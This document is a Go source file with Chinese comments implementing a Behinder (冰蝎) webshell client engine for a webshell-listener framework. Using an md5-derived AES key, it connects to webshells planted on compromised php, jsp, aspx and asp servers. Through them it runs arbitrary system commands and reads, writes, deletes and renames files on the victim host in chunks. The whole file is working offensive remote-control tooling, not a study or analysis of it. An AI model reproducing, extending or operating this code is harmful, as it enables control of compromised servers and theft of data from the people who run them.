// Package behinder 是冰蝎（Behinder v3/v4 默认协议）引擎。
//
// 它和 engines/godzilla 完全同构：对外只暴露 engines.Engine / Session 那套
// 接口，bridge 与 master 侧没有任何改动——换引擎的差别只体现在「连接参数」
// 与「载荷形态」上：
//
//	哥斯拉   pass + key + 加密器名（14 种），入口马固定，之后靠 methodName 驱动
//	冰蝎     **只有口令**，密钥 = md5(口令)[:16]；每次请求现场投一段可执行代码
//
// 所以本引擎的 Open 只需要 (地址, 口令, 脚本类型)，脚本类型缺省从 URL 后缀推断。
package behinder

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"strings"
	"sync"
	"time"

	"xuantong/webshelllistener/engines"
	"xuantong/webshelllistener/engines/behinder/client"
	"xuantong/webshelllistener/engines/behinder/codec"
	"xuantong/webshelllistener/engines/behinder/payload"
)

// Engine 是冰蝎引擎。
type Engine struct {
	// Timeout 单次 RPC 超时。
	Timeout time.Duration
}

// New 创建引擎。
func New() *Engine { return &Engine{Timeout: 20 * time.Second} }

// Name 返回引擎标识（与 Host.Engine 对应）。
func (e *Engine) Name() string { return "behinder" }

// DetectLang 从地址或凭据推断脚本类型。
func DetectLang(addr, typ string) (codec.Lang, error) {
	if strings.TrimSpace(typ) != "" {
		if l, err := codec.NormalizeLang(typ); err == nil {
			return l, nil
		}
	}
	return codec.DetectLangFromURL(addr)
}

// Open 建立（或复用）到冰蝎马的会话。
func (e *Engine) Open(ctx context.Context, h *engines.Host) (engines.Session, error) {
	if strings.TrimSpace(h.Addr) == "" {
		return nil, fmt.Errorf("缺少马地址")
	}
	lang, err := DetectLang(h.Addr, h.Cred.Codec)
	if err != nil {
		return nil, fmt.Errorf("无法判断脚本类型：%w（可在连接时显式指定 php/jsp/aspx/asp）", err)
	}

	key := strings.TrimSpace(h.Cred.Key)
	if key == "" {
		if h.Cred.Pass == "" {
			return nil, fmt.Errorf("缺少连接口令")
		}
		key = codec.KeyFromPass(h.Cred.Pass)
	}
	if len(key) != codec.KeyLen {
		return nil, fmt.Errorf("冰蝎密钥应为 md5(口令) 前 16 位（16 字节），实际 %d 字节", len(key))
	}

	timeout := e.Timeout
	if timeout <= 0 {
		timeout = 20 * time.Second
	}
	cli, err := client.New(client.Config{
		URL:      h.Addr,
		Key:      key,
		Lang:     lang,
		Timeout:  timeout,
		Insecure: true,
	})
	if err != nil {
		return nil, err
	}
	s := &session{c: cli, lang: lang, key: key, block: blockLimit(lang)}

	// 握手：跑一次 info。冰蝎没有「bootstrap」概念，但这次请求会顺手把密钥写进
	// 目标会话（PHP/ASP 的马在收到第一个包时才 session_start），失败即视为不通。
	if _, err := s.Info(ctx); err != nil {
		return nil, fmt.Errorf("连接失败（%s）：%w", lang, err)
	}
	return s, nil
}

// blockLimit 是单次分片字节数。
//
// 四个语言的「参数能带多大」不一样：
//
//	php   参数内嵌在 PHP 源码里 → 只受 post_max_size 限制，给 256KB
//	asp   参数内嵌在 VBScript 源码里 → 受 IIS AspMaxRequestEntityAllowed(200KB) 限制
//	jsp   参数走请求体第二行 → 受容器 maxPostSize 限制，但 Tomcat 还要先过
//	      readLine 取类体，给 46KB（与冰蝎官方 BUFFSIZE 一致）
//	aspx  参数跟在官方程序集后面 → 与冰蝎官方一致 46KB
func blockLimit(l codec.Lang) int64 {
	switch l {
	case codec.LangPHP:
		return 256 * 1024
	default:
		return 46080
	}
}

// session 是冰蝎会话实现。
type session struct {
	c     *client.Client
	lang  codec.Lang
	key   string
	block int64
	mu    sync.Mutex
}

func (s *session) cdc() (*codec.Codec, error) { return codec.New(s.lang, s.key) }

// ---------------------------------------------------------------- 统一动作分发

// call 走「自写载荷」协议（php / asp / jsp）。
func (s *session) call(ctx context.Context, act string, p payload.Params) ([]byte, error) {
	if p == nil {
		p = payload.Params{}
	}
	p["act"] = []byte(act)
	cdc, err := s.cdc()
	if err != nil {
		return nil, err
	}
	req, err := payload.Build(cdc, p)
	if err != nil {
		return nil, err
	}
	s.mu.Lock()
	plain, err := s.c.Call(ctx, req)
	s.mu.Unlock()
	if err != nil {
		return nil, err
	}
	debugDump("明文", plain)
	status, msg, err := payload.Parse(plain)
	if err != nil {
		return nil, err
	}
	if status != "success" {
		return nil, fmt.Errorf("%s", strings.TrimSpace(string(msg)))
	}
	return msg, nil
}

// callASPX 走冰蝎官方 C# 载荷：返回 JSON 里各字段（已 base64 解码一次）。
func (s *session) callASPX(ctx context.Context, act string, p payload.Params) (map[string]string, error) {
	if p == nil {
		p = payload.Params{}
	}
	p["act"] = []byte(act)
	cdc, err := s.cdc()
	if err != nil {
		return nil, err
	}
	a, err := payload.PickASPX(p, s.block)
	if err != nil {
		return nil, err
	}
	req, err := payload.BuildASPX(cdc, a)
	if err != nil {
		return nil, err
	}
	s.mu.Lock()
	body, err := s.c.Call(ctx, req)
	s.mu.Unlock()
	if err != nil {
		return nil, err
	}
	debugDump("aspx 明文", body)
	m, err := payload.ParseOfficial(body)
	if err != nil {
		return nil, err
	}
	if st := strings.TrimSpace(m["status"]); st != "" && st != "success" {
		return nil, fmt.Errorf("%s", strings.TrimSpace(m["msg"]))
	}
	return m, nil
}

// ---------------------------------------------------------------- Session

// Exec 执行系统命令。
func (s *session) Exec(ctx context.Context, cmd string) (string, error) {
	if err := ctx.Err(); err != nil {
		return "", err
	}
	if s.lang == codec.LangASPX {
		m, err := s.callASPX(ctx, "cmd", payload.Params{"cmd": []byte(cmd)})
		if err != nil {
			return "", err
		}
		return m["msg"], nil
	}
	out, err := s.call(ctx, "cmd", payload.Params{"cmd": []byte(cmd)})
	if err != nil {
		return "", err
	}
	return string(out), nil
}

// Info 返回基础信息（键与哥斯拉引擎一致，bridge 的 probe 逻辑不需要改）。
func (s *session) Info(ctx context.Context) (map[string]string, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	if s.lang == codec.LangASPX {
		m, err := s.callASPX(ctx, "info", payload.Params{})
		if err != nil {
			return nil, err
		}
		// 官方 BasicInfo.dll 的 msg 是一段 JSON（值再 base64 一层）
		inner := map[string]string{}
		if err := json.Unmarshal([]byte(m["msg"]), &inner); err != nil {
			return map[string]string{}, nil
		}
		out := map[string]string{}
		put := func(dst, src string) {
			if v := strings.TrimSpace(inner[src]); v != "" {
				if dec, derr := base64.StdEncoding.DecodeString(v); derr == nil {
					out[dst] = string(dec)
					return
				}
				out[dst] = v
			}
		}
		put("OsInfo", "osInfo")
		put("ProcessArch", "arch")
		put("CurrentDir", "currentPath")
		put("FileRoot", "currentPath")
		put("LocalIp", "localIp")
		put("DriveList", "driveList")
		return out, nil
	}
	raw, err := s.call(ctx, "info", nil)
	if err != nil {
		return nil, err
	}
	return payload.ParseKV(raw), nil
}

// ListDir 列目录。
func (s *session) ListDir(ctx context.Context, path string) ([]engines.Entry, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	if s.lang == codec.LangASPX {
		m, err := s.callASPX(ctx, "ls", payload.Params{"path": []byte(path)})
		if err != nil {
			return nil, err
		}
		rows, err := payload.ParseOfficialList([]byte(m["msg"]))
		if err != nil {
			return nil, err
		}
		out := make([]engines.Entry, 0, len(rows))
		for _, r := range rows {
			out = append(out, engines.Entry{Name: r.Name, Size: r.Size, IsDir: r.IsDir, Time: r.Time, Perm: r.Perm})
		}
		return out, nil
	}
	raw, err := s.call(ctx, "ls", payload.Params{"path": []byte(path)})
	if err != nil {
		return nil, err
	}
	rows := payload.ParseList(raw)
	out := make([]engines.Entry, 0, len(rows))
	for _, r := range rows {
		out = append(out, engines.Entry{Name: r.Name, Size: r.Size, IsDir: r.IsDir, Time: r.Time, Perm: r.Perm})
	}
	return out, nil
}

// ReadFile 读整个文件。
//
// 统一按分片循环读：ASP 的载荷是 VBScript 逐字节异或，单次传几百 KB 会很慢
// （甚至撞上请求超时），分片读能把每次响应压到 46KB。
func (s *session) ReadFile(ctx context.Context, path string) ([]byte, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	if s.lang == codec.LangASPX {
		// 官方 download 模式是「裸回文件内容」，不解密
		cdc, err := s.cdc()
		if err != nil {
			return nil, err
		}
		a, err := payload.PickASPX(payload.Params{"act": []byte("read"), "path": []byte(path), "off": []byte("0"), "n": []byte("0")}, s.block)
		if err != nil {
			return nil, err
		}
		req, err := payload.BuildASPX(cdc, a)
		if err != nil {
			return nil, err
		}
		s.mu.Lock()
		raw, err := s.c.CallRaw(ctx, req)
		s.mu.Unlock()
		return raw, err
	}
	size, err := s.FileSize(ctx, path)
	if err != nil {
		return nil, err
	}
	if size == 0 {
		return []byte{}, nil
	}
	out := make([]byte, 0, size)
	off := int64(0)
	for off < size {
		n := int(s.block)
		if rem := size - off; rem < int64(n) {
			n = int(rem)
		}
		chunk, err := s.ReadChunk(ctx, path, off, n)
		if err != nil {
			return nil, err
		}
		if len(chunk) == 0 {
			break
		}
		out = append(out, chunk...)
		off += int64(len(chunk))
	}
	return out, nil
}

// WriteFile 覆盖写整个文件（按分片推进，避免一次吃掉整份文件）。
func (s *session) WriteFile(ctx context.Context, path string, data []byte) error {
	if err := ctx.Err(); err != nil {
		return err
	}
	if err := s.PrepareUpload(ctx, path); err != nil {
		return err
	}
	block := int(s.block)
	if block <= 0 {
		block = 46080
	}
	for off := 0; off < len(data); off += block {
		end := off + block
		if end > len(data) {
			end = len(data)
		}
		if err := s.WriteChunk(ctx, path, int64(off), data[off:end]); err != nil {
			return err
		}
	}
	if len(data) == 0 {
		return s.WriteChunk(ctx, path, 0, nil)
	}
	return nil
}

// Delete 删除文件或（空）目录。
func (s *session) Delete(ctx context.Context, path string) error {
	if err := ctx.Err(); err != nil {
		return err
	}
	if s.lang == codec.LangASPX {
		_, err := s.callASPX(ctx, "rm", payload.Params{"path": []byte(path)})
		return err
	}
	_, err := s.call(ctx, "rm", payload.Params{"path": []byte(path)})
	return err
}

// Close 释放会话（冰蝎的会话在服务端，客户端只需丢弃 Cookie）。
func (s *session) Close() error { return nil }

// ---------------------------------------------------------------- 文件操作面

// Mkdir 建目录（对应 master 0xB1）。
func (s *session) Mkdir(ctx context.Context, path string) error {
	if err := ctx.Err(); err != nil {
		return err
	}
	if s.lang == codec.LangASPX {
		_, err := s.callASPX(ctx, "mkdir", payload.Params{"path": []byte(path)})
		return err
	}
	_, err := s.call(ctx, "mkdir", payload.Params{"path": []byte(path)})
	return err
}

// Rename 移动/重命名（对应 master 0xB0）。
func (s *session) Rename(ctx context.Context, from, to string) error {
	if err := ctx.Err(); err != nil {
		return err
	}
	if s.lang == codec.LangASPX {
		_, err := s.callASPX(ctx, "mv", payload.Params{"path": []byte(from), "to": []byte(to)})
		return err
	}
	_, err := s.call(ctx, "mv", payload.Params{"path": []byte(from), "to": []byte(to)})
	return err
}

// ---------------------------------------------------------------- 分片文件面

// FileSize 取远端文件字节数。
func (s *session) FileSize(ctx context.Context, path string) (int64, error) {
	if err := ctx.Err(); err != nil {
		return -1, err
	}
	if s.lang == codec.LangASPX {
		// 官方载荷没有 size 模式：列父目录挑同名项
		dir, name := splitPath(path)
		entries, err := s.ListDir(ctx, dir)
		if err != nil {
			return -1, err
		}
		for _, e := range entries {
			if e.Name == name && !e.IsDir {
				return e.Size, nil
			}
		}
		return -1, fmt.Errorf("文件不存在: %s", path)
	}
	raw, err := s.call(ctx, "size", payload.Params{"path": []byte(path)})
	if err != nil {
		return -1, err
	}
	var n int64
	if _, err := fmt.Sscanf(strings.TrimSpace(string(raw)), "%d", &n); err != nil {
		return -1, fmt.Errorf("无法解析文件大小: %q", strings.TrimSpace(string(raw)))
	}
	return n, nil
}

// ReadChunk 从 off 读一段。
func (s *session) ReadChunk(ctx context.Context, path string, off int64, n int) ([]byte, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	if s.lang == codec.LangASPX {
		if off%s.block != 0 {
			return s.readChunkFallback(ctx, path, off, n)
		}
		m, err := s.callASPX(ctx, "read", payload.Params{
			"path": []byte(path), "off": []byte(fmt.Sprintf("%d", off)), "n": []byte(fmt.Sprintf("%d", n)),
			"blockSize": []byte(fmt.Sprintf("%d", s.block)),
		})
		if err != nil {
			return nil, err
		}
		return payload.DecodeDouble(m["msg"]), nil
	}
	return s.call(ctx, "read", payload.Params{
		"path": []byte(path), "off": []byte(fmt.Sprintf("%d", off)), "n": []byte(fmt.Sprintf("%d", n)),
	})
}

// readChunkFallback 处理非对齐读：整文件拉回来切片（只在小文件上用到）。
func (s *session) readChunkFallback(ctx context.Context, path string, off int64, n int) ([]byte, error) {
	all, err := s.ReadFile(ctx, path)
	if err != nil {
		return nil, err
	}
	if off >= int64(len(all)) {
		return nil, nil
	}
	end := off + int64(n)
	if end > int64(len(all)) {
		end = int64(len(all))
	}
	return all[off:end], nil
}

// WriteChunk 从 off 写一段。
func (s *session) WriteChunk(ctx context.Context, path string, off int64, data []byte) error {
	if err := ctx.Err(); err != nil {
		return err
	}
	if s.lang == codec.LangASPX {
		if off%s.block != 0 {
			return fmt.Errorf("aspx 分片写要求偏移按 %d 字节对齐（实际 %d）", s.block, off)
		}
		_, err := s.callASPX(ctx, "write", payload.Params{
			"path": []byte(path), "off": []byte(fmt.Sprintf("%d", off)), "data": data,
			"blockSize": []byte(fmt.Sprintf("%d", s.block)),
		})
		return err
	}
	_, err := s.call(ctx, "write", payload.Params{
		"path": []byte(path), "off": []byte(fmt.Sprintf("%d", off)), "data": s.aspData(data),
	})
	return err
}

// aspData 给 ASP 准备文件块。
//
// ASP 的参数通道是「文本」（base64 文本 → UTF-8 字符串），二进制直接塞进去会
// 被字符集转换毁掉，所以这里先把文件块编成 base64 文本，ASP 载荷再用
// BhB64Bin 解回字节。
func (s *session) aspData(data []byte) []byte {
	if s.lang != codec.LangASP {
		return data
	}
	return []byte(base64.StdEncoding.EncodeToString(data))
}

// PrepareUpload 让目标文件进入可接着写的状态。
//
// php/asp/jsp 的写是「不存在就创建」，aspx 官方的 create 模式同样会建文件，
// 所以这里不需要额外准备（早期版本先建空文件反而会让官方 DLL 报「正由另一
// 进程使用」——它的文件句柄在请求结束后才释放）。
func (s *session) PrepareUpload(ctx context.Context, path string) error {
	if err := ctx.Err(); err != nil {
		return err
	}
	return nil
}

// ChunkLimit 是单次写入的建议上限。
func (s *session) ChunkLimit() int { return int(s.block) }

// Caps 自述能力：四种脚本都有完整文件面（含分片）。
func (e *Engine) Caps() []string { return []string{engines.CapFileStream} }

// Usage 返回 add 指令里冰蝎的用法。
func (e *Engine) Usage() string {
	return "bx-host-add <addr> <pass> [lang] [remark]"
}

// ParseArgs 解析冰蝎的连接参数：
//
//	bx-host-add <addr> <pass> [lang] [remark]
//
// 冰蝎**没有独立密钥**——16 字节 AES 密钥就是 md5(口令) 的十六进制前 16 位，
// 所以这里只要口令；脚本类型（php/jsp/aspx/asp）缺省按地址后缀推断，也可以
// 显式写在口令后面（写成 php/jsp/jspx/aspx/ashx/asp 才会被当成类型，其余
// 位置的词都算备注）。
func (e *Engine) ParseArgs(args []string) (engines.Credentials, string, error) {
	if len(args) < 2 {
		return engines.Credentials{}, "", fmt.Errorf("用法: %s", e.Usage())
	}
	addr := strings.TrimSpace(args[0])
	pass := args[1]
	if addr == "" {
		return engines.Credentials{}, "", fmt.Errorf("缺少马地址")
	}
	if pass == "" {
		return engines.Credentials{}, "", fmt.Errorf("冰蝎连接必须给出口令（%s）", e.Usage())
	}
	cred := engines.Credentials{
		Pass: pass,
		Key:  codec.KeyFromPass(pass), // 冰蝎密钥 = md5(口令)[:16]
	}
	rest := args[2:]
	if len(rest) > 0 {
		if lang, err := codec.NormalizeLang(rest[0]); err == nil && isLangToken(rest[0]) {
			cred.Codec = string(lang)
			rest = rest[1:]
		}
	}
	remark := ""
	if len(rest) > 0 {
		remark = strings.Join(rest, " ")
	}
	return cred, remark, nil
}

// isLangToken 判断一个词是不是「脚本类型」而不是备注。
func isLangToken(s string) bool {
	switch strings.ToLower(strings.TrimSpace(s)) {
	case "php", "php3", "php4", "php5", "phtml", "jsp", "jspx", "jspf",
		"aspx", "ashx", "asmx", "ascx", "asp", "asa":
		return true
	}
	return false
}

func init() { engines.Register(New()) }

// debugDump 在 BH_DEBUG=1 时把马回来的明文打到 stderr（排障用）。
func debugDump(tag string, b []byte) {
	if os.Getenv("BH_DEBUG") == "" {
		return
	}
	s := string(b)
	if len(s) > 1200 {
		s = s[:1200] + "…"
	}
	fmt.Fprintf(os.Stderr, "[bh-debug %s] %s\n", tag, s)
}

// splitPath 拆出父目录与文件名（兼容 / 与 \）。
func splitPath(p string) (dir, name string) {
	p = strings.TrimRight(p, "/\\")
	i := strings.LastIndexAny(p, "/\\")
	if i < 0 {
		return ".", p
	}
	dir = p[:i]
	if dir == "" {
		dir = "/"
	}
	return dir, p[i+1:]
}
